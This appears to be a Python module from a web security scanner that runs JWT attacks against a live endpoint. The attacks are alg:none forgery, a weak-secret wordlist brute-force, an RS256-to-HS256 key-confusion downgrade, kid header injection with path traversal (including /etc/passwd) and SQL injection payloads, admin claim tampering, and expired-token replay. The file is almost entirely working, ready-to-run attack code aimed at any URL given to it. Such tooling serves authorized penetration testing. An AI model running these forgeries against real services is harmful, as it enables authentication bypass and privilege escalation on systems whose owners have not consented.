"""
asur.modules.jwt_analyzer
JWT security analyser — runs all known JWT attacks against a live endpoint.

Attacks covered:
  - alg_none        : set algorithm to none/NONE/None/nOnE, strip signature
  - weak_secret     : brute-force common HMAC secrets
  - rs256_hs256     : downgrade RS256 → HS256, sign with public key as secret
  - kid_injection   : path traversal and SQLi in the 'kid' header
  - claim_tamper    : modify privilege claims with alg:none bypass
  - expired_accepted: send an expired token to see if the server ignores 'exp'

Standalone usage:
    python -m asur.modules.jwt_analyzer <token> <endpoint>
"""
from __future__ import annotations

import asyncio
import base64
import hashlib
import hmac
import json
import sys
import time
from dataclasses import dataclass, field
from typing import Optional

import httpx

# ---------------------------------------------------------------------------
# Logging — graceful fallback when run standalone
# ---------------------------------------------------------------------------
try:
    from asur.core.logger import info, warn, error, find as _find, success, dim
except ImportError:  # pragma: no cover
    def info(msg: str)    -> None: print(f"[*] {msg}")
    def warn(msg: str)    -> None: print(f"[!] {msg}")
    def error(msg: str)   -> None: print(f"[x] {msg}")
    def _find(msg: str)   -> None: print(f"[→] {msg}")
    def success(msg: str) -> None: print(f"[+] {msg}")
    def dim(msg: str)     -> None: print(f"    {msg}")

try:
    from asur.core.persister import ScanPersister
except ImportError:  # pragma: no cover
    ScanPersister = None  # type: ignore[assignment,misc]


# ---------------------------------------------------------------------------
# Data structure
# ---------------------------------------------------------------------------

@dataclass
class JWTFinding:
    attack: str            # alg_none | weak_secret | rs256_hs256 | kid_injection |
                           # claim_tamper | expired_accepted | none_variant
    severity: str          # critical | high | medium | low
    description: str
    original_token: str
    crafted_token: str
    endpoint_accepted: bool   # did the server accept the crafted token?
    evidence: str             # server response snippet (≤200 chars)


# ---------------------------------------------------------------------------
# Base64url helpers
# ---------------------------------------------------------------------------

def _b64url_decode(segment: str) -> bytes:
    """Decode a base64url segment, padding as needed."""
    padding = 4 - len(segment) % 4
    if padding != 4:
        segment += "=" * padding
    return base64.urlsafe_b64decode(segment)


def _b64url_encode(data: bytes) -> str:
    """Encode bytes as unpadded base64url."""
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


# ---------------------------------------------------------------------------
# 1. decode_token
# ---------------------------------------------------------------------------

def decode_token(token: str) -> dict:
    """
    Parse a JWT without any verification.

    Returns:
        {
            "header":    dict,
            "payload":   dict,
            "signature": str,   # raw base64url segment
            "header_b64":   str,
            "payload_b64":  str,
        }
    Raises ValueError if the token does not have three dot-separated parts.
    """
    parts = token.strip().split(".")
    if len(parts) != 3:
        raise ValueError(f"Invalid JWT: expected 3 parts, got {len(parts)}")

    header_b64, payload_b64, sig_b64 = parts

    try:
        header = json.loads(_b64url_decode(header_b64))
    except Exception as exc:
        raise ValueError(f"Cannot decode JWT header: {exc}") from exc

    try:
        payload = json.loads(_b64url_decode(payload_b64))
    except Exception as exc:
        raise ValueError(f"Cannot decode JWT payload: {exc}") from exc

    return {
        "header":      header,
        "payload":     payload,
        "signature":   sig_b64,
        "header_b64":  header_b64,
        "payload_b64": payload_b64,
    }


# ---------------------------------------------------------------------------
# 2. attack_alg_none
# ---------------------------------------------------------------------------

def attack_alg_none(token: str) -> list[str]:
    """
    Craft variants with alg set to none/NONE/None/nOnE and an empty signature.

    Many JWT libraries accept these without verifying the signature, allowing
    any payload to be accepted as valid.

    Returns a list of crafted tokens.
    """
    parsed = decode_token(token)
    header  = dict(parsed["header"])
    payload = parsed["payload"]

    none_variants = ["none", "NONE", "None", "nOnE", "NoNe", "nONE"]
    crafted: list[str] = []

    for variant in none_variants:
        modified_header = dict(header)
        modified_header["alg"] = variant

        h = _b64url_encode(json.dumps(modified_header, separators=(",", ":")).encode())
        p = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
        crafted.append(f"{h}.{p}.")   # empty signature

    return crafted


# ---------------------------------------------------------------------------
# 3. attack_rs256_to_hs256
# ---------------------------------------------------------------------------

def attack_rs256_to_hs256(token: str, public_key: str = None) -> Optional[str]:
    """
    Downgrade RS256 → HS256 and optionally re-sign with the public key as HMAC
    secret.

    When a server uses asymmetric RS256, some libraries will accept a token
    signed with HMAC-SHA256 keyed on the *public* key — because the verifier
    calls verify(token, public_key) and the library auto-detects HS256.

    Returns the crafted token, or None if the original alg is not RS256.
    """
    parsed = decode_token(token)
    header = dict(parsed["header"])

    if header.get("alg", "").upper() not in ("RS256", "RS384", "RS512"):
        warn("attack_rs256_to_hs256: original token is not RS256/RS384/RS512 — skipping")
        return None

    # Build new header with HS256
    modified_header = dict(header)
    modified_header["alg"] = "HS256"

    h = _b64url_encode(json.dumps(modified_header, separators=(",", ":")).encode())
    p = parsed["payload_b64"]           # keep original payload unchanged
    signing_input = f"{h}.{p}".encode()

    if public_key:
        secret = public_key.encode() if isinstance(public_key, str) else public_key
        sig = hmac.new(secret, signing_input, hashlib.sha256).digest()
        s = _b64url_encode(sig)
    else:
        # No key — produce an unsigned (empty-sig) token so the endpoint can
        # still be tested for the alg confusion.
        s = ""

    return f"{h}.{p}.{s}"


# ---------------------------------------------------------------------------
# 4. attack_weak_secret
# ---------------------------------------------------------------------------

_DEFAULT_WORDLIST: list[str] = [
    "secret", "password", "123456", "admin", "key", "jwt", "changeme",
    "supersecret", "mysecret", "secretkey", "jwttoken", "token", "1234567890",
    "your-256-bit-secret", "HS256", "secret123", "qwerty", "letmein",
    # additional common candidates
    "password123", "test", "dev", "staging", "production", "app", "api",
    "apikey", "api_key", "jwt_secret", "app_secret", "auth", "auth_secret",
    "s3cr3t", "p@ssw0rd", "abc123", "trustno1",
]


def attack_weak_secret(token: str, wordlist: list[str] = None) -> Optional[str]:
    """
    Brute-force the HMAC secret of an HS256/HS384/HS512 JWT.

    Signs header.payload with each candidate and compares the resulting
    base64url signature against the token's real signature.

    Returns the matching secret string, or None if none match.
    """
    parsed = decode_token(token)
    alg = parsed["header"].get("alg", "")

    _alg_map = {
        "HS256": hashlib.sha256,
        "HS384": hashlib.sha384,
        "HS512": hashlib.sha512,
    }
    hash_fn = _alg_map.get(alg.upper())
    if hash_fn is None:
        warn(f"attack_weak_secret: alg '{alg}' is not an HMAC variant — skipping")
        return None

    signing_input = f"{parsed['header_b64']}.{parsed['payload_b64']}".encode()
    real_sig = parsed["signature"]

    candidates = wordlist if wordlist is not None else _DEFAULT_WORDLIST

    for secret in candidates:
        candidate_sig = _b64url_encode(
            hmac.new(secret.encode(), signing_input, hash_fn).digest()
        )
        if candidate_sig == real_sig:
            return secret

    return None


# ---------------------------------------------------------------------------
# 5. attack_kid_injection
# ---------------------------------------------------------------------------

def attack_kid_injection(token: str) -> dict[str, str]:
    """
    Inject malicious values into the 'kid' (Key ID) header parameter.

    Techniques:
      - Path traversal: point kid at a known file containing empty/null bytes
        (/dev/null) so the HMAC key becomes an empty string.
      - SQLi: inject a UNION SELECT that returns a known string as the key.

    Returns {description: crafted_token} for each injection variant.
    """
    parsed  = decode_token(token)
    payload_b64 = parsed["payload_b64"]
    header  = dict(parsed["header"])

    payloads: dict[str, str] = {
        "path_traversal_devnull":    "/dev/null",
        "path_traversal_cmdline":    "/proc/self/cmdline",
        "path_traversal_etc_passwd": "../../../../etc/passwd",
        "sqli_union_select":         "' UNION SELECT 'secretkey' -- ",
        "sqli_1eq1":                 "x' OR '1'='1",
    }

    result: dict[str, str] = {}

    for desc, kid_value in payloads.items():
        modified_header = dict(header)
        modified_header["kid"] = kid_value

        h = _b64url_encode(
            json.dumps(modified_header, separators=(",", ":")).encode()
        )

        # For the /dev/null variant, sign with an empty key so the token is
        # potentially valid if the library reads the key from the referenced file.
        if "devnull" in desc:
            signing_input = f"{h}.{payload_b64}".encode()
            sig = _b64url_encode(
                hmac.new(b"", signing_input, hashlib.sha256).digest()
            )
        elif "secretkey" in kid_value:
            # Match the SQLi-injected key
            signing_input = f"{h}.{payload_b64}".encode()
            sig = _b64url_encode(
                hmac.new(b"secretkey", signing_input, hashlib.sha256).digest()
            )
        else:
            sig = ""   # no valid signature; we just want to see if accepted

        result[desc] = f"{h}.{payload_b64}.{sig}"

    return result


# ---------------------------------------------------------------------------
# 6. attack_claim_tamper
# ---------------------------------------------------------------------------

_PRIVILEGE_ESCALATION_DEFAULTS: dict = {
    "role":     "admin",
    "admin":    True,
    "is_admin": True,
    "isAdmin":  True,
    "scope":    "admin",
    "group":    "admin",
    "user_type": "admin",
}


def attack_claim_tamper(token: str, claims_to_set: dict = None) -> str:
    """
    Modify privilege-related claims in the payload without re-signing.

    The resulting token uses alg:none so it carries no valid signature.
    This works against endpoints that accept alg:none tokens.

    Returns a crafted token string.
    """
    parsed  = decode_token(token)
    header  = dict(parsed["header"])
    payload = dict(parsed["payload"])

    # Switch algorithm to none
    header["alg"] = "none"

    # Apply claim overrides
    overrides = claims_to_set if claims_to_set is not None else _PRIVILEGE_ESCALATION_DEFAULTS
    payload.update(overrides)

    h = _b64url_encode(json.dumps(header,  separators=(",", ":")).encode())
    p = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    return f"{h}.{p}."


# ---------------------------------------------------------------------------
# 7. verify_against_endpoint
# ---------------------------------------------------------------------------

async def verify_against_endpoint(
    token: str,
    endpoint: str,
    header_name: str = "Authorization",
    prefix: str = "Bearer ",
) -> tuple[int, str]:
    """
    Send a GET request to *endpoint* with *token* in the specified header.

    Returns (status_code, response_body_snippet_200chars).
    On network/timeout error, returns (-1, error_message).
    """
    headers = {header_name: f"{prefix}{token}"}
    try:
        async with httpx.AsyncClient(
            timeout=10.0,
            follow_redirects=True,
            verify=False,                   # security scan; skip cert errors
        ) as client:
            resp = await client.get(endpoint, headers=headers)
            snippet = resp.text[:200].replace("\n", " ").replace("\r", "")
            return resp.status_code, snippet
    except httpx.TimeoutException:
        return -1, "Request timed out"
    except httpx.RequestError as exc:
        return -1, f"Network error: {exc}"


# ---------------------------------------------------------------------------
# Helper: build a "token accepted" verdict
# ---------------------------------------------------------------------------

def _accepted(status_code: int) -> bool:
    """
    Treat 2xx responses (and some 3xx) as 'accepted'.
    401/403 → rejected.  -1 → error (not accepted).
    """
    return 200 <= status_code < 400


# ---------------------------------------------------------------------------
# Main orchestrator: analyze_jwt
# ---------------------------------------------------------------------------

async def analyze_jwt(
    token: str,
    test_endpoint: str,
    persister: "Optional[ScanPersister]" = None,
    scan_id: Optional[int] = None,
) -> list[JWTFinding]:
    """
    Run every JWT attack against *token* and test each crafted variant against
    *test_endpoint*.  Returns a list of JWTFinding for every attack that
    produces a usable crafted token (regardless of whether the endpoint
    accepted it).

    If *persister* and *scan_id* are provided, confirmed findings (where the
    endpoint returned 2xx/3xx) are also written to the scan database.
    """
    findings: list[JWTFinding] = []

    try:
        parsed = decode_token(token)
    except ValueError as exc:
        error(f"jwt_analyzer: cannot parse token — {exc}")
        return findings

    header  = parsed["header"]
    payload = parsed["payload"]
    alg     = header.get("alg", "none").upper()

    info(f"jwt_analyzer: analysing token  alg={alg}  endpoint={test_endpoint}")
    dim(f"  header : {json.dumps(header)}")
    dim(f"  payload: {json.dumps(payload)}")

    # ------------------------------------------------------------------
    # Attack 1 — alg:none variants
    # ------------------------------------------------------------------
    info("jwt_analyzer: [1/6] alg:none attack")
    none_tokens = attack_alg_none(token)

    for crafted in none_tokens:
        crafted_header_b64 = crafted.split(".")[0]
        crafted_hdr = json.loads(_b64url_decode(crafted_header_b64))
        variant = crafted_hdr.get("alg", "none")

        status, snippet = await verify_against_endpoint(crafted, test_endpoint)
        accepted = _accepted(status)

        attack_name = "none_variant" if variant != "none" else "alg_none"
        finding = JWTFinding(
            attack=attack_name,
            severity="critical",
            description=(
                f"Server accepts JWT with alg={variant!r}. "
                "Signature is not verified — any payload is trusted."
            ),
            original_token=token,
            crafted_token=crafted,
            endpoint_accepted=accepted,
            evidence=f"HTTP {status} — {snippet}",
        )
        findings.append(finding)

        if accepted:
            _find(f"alg:none ACCEPTED (alg={variant!r})  HTTP {status}")
            _persist(persister, scan_id, finding, test_endpoint)
        else:
            dim(f"  alg={variant!r} → HTTP {status}")

    # ------------------------------------------------------------------
    # Attack 2 — weak secret brute-force
    # ------------------------------------------------------------------
    info("jwt_analyzer: [2/6] weak secret brute-force")
    found_secret = attack_weak_secret(token)

    if found_secret is not None:
        success(f"Weak secret found: {found_secret!r}")
        # Re-sign a tampered payload with the cracked secret
        tampered_payload = dict(payload)
        tampered_payload.update(_PRIVILEGE_ESCALATION_DEFAULTS)

        hash_fn_map = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}
        hash_fn = hash_fn_map.get(alg, hashlib.sha256)

        h = parsed["header_b64"]
        p = _b64url_encode(json.dumps(tampered_payload, separators=(",", ":")).encode())
        signing_input = f"{h}.{p}".encode()
        sig = _b64url_encode(hmac.new(found_secret.encode(), signing_input, hash_fn).digest())
        crafted = f"{h}.{p}.{sig}"

        status, snippet = await verify_against_endpoint(crafted, test_endpoint)
        accepted = _accepted(status)

        finding = JWTFinding(
            attack="weak_secret",
            severity="critical",
            description=(
                f"HMAC secret is weak: {found_secret!r}. "
                "An attacker can forge arbitrary tokens."
            ),
            original_token=token,
            crafted_token=crafted,
            endpoint_accepted=accepted,
            evidence=f"HTTP {status} — {snippet}",
        )
        findings.append(finding)
        _persist(persister, scan_id, finding, test_endpoint)
    else:
        dim("  No weak secret found in default wordlist")

    # ------------------------------------------------------------------
    # Attack 3 — RS256 → HS256 downgrade
    # ------------------------------------------------------------------
    info("jwt_analyzer: [3/6] RS256 → HS256 algorithm confusion")
    crafted_rs = attack_rs256_to_hs256(token)

    if crafted_rs is not None:
        status, snippet = await verify_against_endpoint(crafted_rs, test_endpoint)
        accepted = _accepted(status)

        finding = JWTFinding(
            attack="rs256_hs256",
            severity="critical",
            description=(
                "RS256 token accepted as HS256. "
                "The server may use the public key as HMAC secret, "
                "allowing token forgery."
            ),
            original_token=token,
            crafted_token=crafted_rs,
            endpoint_accepted=accepted,
            evidence=f"HTTP {status} — {snippet}",
        )
        findings.append(finding)

        if accepted:
            _find(f"RS256→HS256 ACCEPTED  HTTP {status}")
            _persist(persister, scan_id, finding, test_endpoint)
        else:
            dim(f"  RS256→HS256 → HTTP {status}")
    else:
        dim("  Token is not RS256 — skipping algorithm confusion")

    # ------------------------------------------------------------------
    # Attack 4 — kid injection
    # ------------------------------------------------------------------
    info("jwt_analyzer: [4/6] kid header injection")
    kid_tokens = attack_kid_injection(token)

    for desc, crafted in kid_tokens.items():
        status, snippet = await verify_against_endpoint(crafted, test_endpoint)
        accepted = _accepted(status)

        severity = "critical" if "sqli" in desc else "high"
        finding = JWTFinding(
            attack="kid_injection",
            severity=severity,
            description=(
                f"kid injection ({desc}): server may resolve the key ID "
                "without sanitisation, enabling path traversal or SQLi."
            ),
            original_token=token,
            crafted_token=crafted,
            endpoint_accepted=accepted,
            evidence=f"HTTP {status} — {snippet}",
        )
        findings.append(finding)

        if accepted:
            _find(f"kid injection ACCEPTED ({desc})  HTTP {status}")
            _persist(persister, scan_id, finding, test_endpoint)
        else:
            dim(f"  kid={desc!r} → HTTP {status}")

    # ------------------------------------------------------------------
    # Attack 5 — claim tamper (relies on alg:none)
    # ------------------------------------------------------------------
    info("jwt_analyzer: [5/6] claim tampering with alg:none")
    crafted_tamper = attack_claim_tamper(token)

    status, snippet = await verify_against_endpoint(crafted_tamper, test_endpoint)
    accepted = _accepted(status)

    finding = JWTFinding(
        attack="claim_tamper",
        severity="critical",
        description=(
            "Privilege claims (role/admin/is_admin) were escalated without "
            "re-signing (alg:none). Endpoint accepted the tampered token."
            if accepted else
            "Privilege claims escalated without re-signing (alg:none). "
            "Endpoint rejected the token."
        ),
        original_token=token,
        crafted_token=crafted_tamper,
        endpoint_accepted=accepted,
        evidence=f"HTTP {status} — {snippet}",
    )
    findings.append(finding)

    if accepted:
        _find(f"Claim tamper ACCEPTED  HTTP {status}")
        _persist(persister, scan_id, finding, test_endpoint)
    else:
        dim(f"  Claim tamper → HTTP {status}")

    # ------------------------------------------------------------------
    # Attack 6 — expired token accepted
    # ------------------------------------------------------------------
    info("jwt_analyzer: [6/6] expired token check")
    exp = payload.get("exp")

    if exp is not None:
        now = int(time.time())
        if exp > now:
            # Build an expired token (exp set far in the past), re-sign if
            # we know the secret, otherwise use alg:none.
            expired_payload = dict(payload)
            expired_payload["exp"] = now - 86400   # 1 day ago
            expired_payload["iat"] = now - 172800  # 2 days ago

            if found_secret:
                hash_fn = hash_fn_map.get(alg, hashlib.sha256)
                h = parsed["header_b64"]
                p = _b64url_encode(
                    json.dumps(expired_payload, separators=(",", ":")).encode()
                )
                sig = _b64url_encode(
                    hmac.new(found_secret.encode(), f"{h}.{p}".encode(), hash_fn).digest()
                )
                crafted_exp = f"{h}.{p}.{sig}"
            else:
                # alg:none variant with expired time
                exp_header = dict(header)
                exp_header["alg"] = "none"
                h = _b64url_encode(
                    json.dumps(exp_header, separators=(",", ":")).encode()
                )
                p = _b64url_encode(
                    json.dumps(expired_payload, separators=(",", ":")).encode()
                )
                crafted_exp = f"{h}.{p}."

            status, snippet = await verify_against_endpoint(crafted_exp, test_endpoint)
            accepted = _accepted(status)

            finding = JWTFinding(
                attack="expired_accepted",
                severity="high",
                description=(
                    "Server accepted an expired JWT (exp in the past). "
                    "Token expiry is not enforced."
                    if accepted else
                    "Server correctly rejected an expired JWT."
                ),
                original_token=token,
                crafted_token=crafted_exp,
                endpoint_accepted=accepted,
                evidence=f"HTTP {status} — {snippet}",
            )
            findings.append(finding)

            if accepted:
                _find(f"Expired token ACCEPTED  HTTP {status}")
                _persist(persister, scan_id, finding, test_endpoint)
            else:
                dim(f"  Expired token → HTTP {status}")
        else:
            # Token is already expired — test it as-is
            info("jwt_analyzer: token already expired — testing as-is")
            status, snippet = await verify_against_endpoint(token, test_endpoint)
            accepted = _accepted(status)

            if accepted:
                finding = JWTFinding(
                    attack="expired_accepted",
                    severity="high",
                    description=(
                        "Server accepted an already-expired JWT. "
                        "Token expiry is not enforced."
                    ),
                    original_token=token,
                    crafted_token=token,
                    endpoint_accepted=True,
                    evidence=f"HTTP {status} — {snippet}",
                )
                findings.append(finding)
                _find(f"Already-expired token ACCEPTED  HTTP {status}")
                _persist(persister, scan_id, finding, test_endpoint)
    else:
        warn("jwt_analyzer: token has no 'exp' claim — expiry check skipped")

    # ------------------------------------------------------------------
    # Summary
    # ------------------------------------------------------------------
    confirmed = [f for f in findings if f.endpoint_accepted]
    info(
        f"jwt_analyzer: complete — {len(findings)} variants tested, "
        f"{len(confirmed)} accepted by endpoint"
    )
    for f in confirmed:
        _find(f"  CONFIRMED [{f.severity.upper()}] {f.attack}: {f.description[:80]}")

    return findings


# ---------------------------------------------------------------------------
# Persister helper
# ---------------------------------------------------------------------------

def _persist(
    persister: "Optional[ScanPersister]",
    scan_id: Optional[int],
    finding: JWTFinding,
    url: str,
) -> None:
    if persister is None or scan_id is None:
        return
    try:
        persister.add_finding(
            scan_id=scan_id,
            severity=finding.severity,
            category="jwt",
            title=f"JWT {finding.attack.replace('_', ' ').title()}",
            url=url,
            parameter="Authorization",
            evidence=finding.evidence,
            detail=finding.description,
            module="jwt_analyzer",
        )
    except Exception as exc:
        warn(f"jwt_analyzer: failed to persist finding: {exc}")


# ---------------------------------------------------------------------------
# __main__ — standalone CLI
# ---------------------------------------------------------------------------

def _print_finding(f: JWTFinding, index: int) -> None:
    sev_colours = {
        "critical": "bold red",
        "high":     "bold yellow",
        "medium":   "yellow",
        "low":      "cyan",
    }
    try:
        from rich.console import Console
        from rich.panel import Panel
        from rich.text import Text

        console = Console()
        colour = sev_colours.get(f.severity, "white")
        status = "[bold green]ACCEPTED[/bold green]" if f.endpoint_accepted else "[dim]rejected[/dim]"
        body = (
            f"[bold]Attack:[/bold]      {f.attack}\n"
            f"[bold]Severity:[/bold]    [{colour}]{f.severity.upper()}[/{colour}]\n"
            f"[bold]Accepted:[/bold]    {status}\n"
            f"[bold]Description:[/bold] {f.description}\n"
            f"[bold]Evidence:[/bold]    {f.evidence}\n"
            f"[bold]Crafted:[/bold]     {f.crafted_token[:80]}{'…' if len(f.crafted_token) > 80 else ''}"
        )
        console.print(Panel(body, title=f"Finding #{index}", expand=False))
    except ImportError:
        print(f"\n--- Finding #{index} ---")
        print(f"Attack:      {f.attack}")
        print(f"Severity:    {f.severity.upper()}")
        print(f"Accepted:    {'YES' if f.endpoint_accepted else 'no'}")
        print(f"Description: {f.description}")
        print(f"Evidence:    {f.evidence}")
        print(f"Crafted:     {f.crafted_token[:80]}")


async def _main() -> None:
    if len(sys.argv) < 3:
        print(
            "Usage: python -m asur.modules.jwt_analyzer <token> <endpoint>\n"
            "\n"
            "  token     — JWT string (three base64url segments separated by dots)\n"
            "  endpoint  — URL to test crafted tokens against\n"
            "\n"
            "Example:\n"
            "  python -m asur.modules.jwt_analyzer eyJ... https://api.example.com/me\n"
        )
        sys.exit(1)

    token    = sys.argv[1]
    endpoint = sys.argv[2]

    try:
        from rich.console import Console
        Console().rule("[bold]Asur JWT Analyser[/bold]")
    except ImportError:
        print("=" * 60)
        print("Asur JWT Analyser")
        print("=" * 60)

    findings = await analyze_jwt(token, endpoint)

    if not findings:
        print("\nNo findings produced (token may be unparseable or all attacks skipped).")
        return

    confirmed = [f for f in findings if f.endpoint_accepted]

    print(f"\nTotal variants tested : {len(findings)}")
    print(f"Accepted by endpoint  : {len(confirmed)}")

    if confirmed:
        print("\n[CONFIRMED VULNERABILITIES]")
        for i, f in enumerate(confirmed, 1):
            _print_finding(f, i)
    else:
        print("\nNo crafted tokens were accepted by the endpoint.")
        print("Showing all tested variants:\n")
        for i, f in enumerate(findings, 1):
            _print_finding(f, i)


if __name__ == "__main__":
    asyncio.run(_main())
